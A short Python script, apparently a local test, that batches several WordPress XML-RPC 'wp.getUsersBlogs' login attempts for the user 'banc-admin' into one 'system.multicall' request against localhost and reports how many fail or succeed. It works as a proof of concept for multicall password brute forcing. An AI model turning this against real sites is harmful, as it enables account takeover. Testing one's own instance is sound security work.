import os,sys,urllib.request,re
MDP=os.environ["MDP"]
url="http://localhost:8971/xmlrpc.php"
def call(m,params): return "<value><struct><member><name>methodName</name><value><string>%s</string></value></member><member><name>params</name><value><array><data>%s</data></array></value></member></struct></value>"%(m,"".join("<value><string>%s</string></value>"%p for p in params))
def multi(pw):
    b="<?xml version='1.0'?><methodCall><methodName>system.multicall</methodName><params><param><value><array><data>"+"".join(call("wp.getUsersBlogs",["banc-admin",p]) for p in pw)+"</data></array></value></param></params></methodCall>"
    r=urllib.request.urlopen(urllib.request.Request(url,b.encode(),{"Content-Type":"text/xml"})).read().decode()
    return len(re.findall("faultCode",r)),r.count("blogid")
print("bon mot de passe seul :",multi([MDP]))
print("9 faux puis le bon   :",multi(["faux%d"%i for i in range(9)]+[MDP]))
print("le bon puis 1 faux   :",multi([MDP,"faux"]))
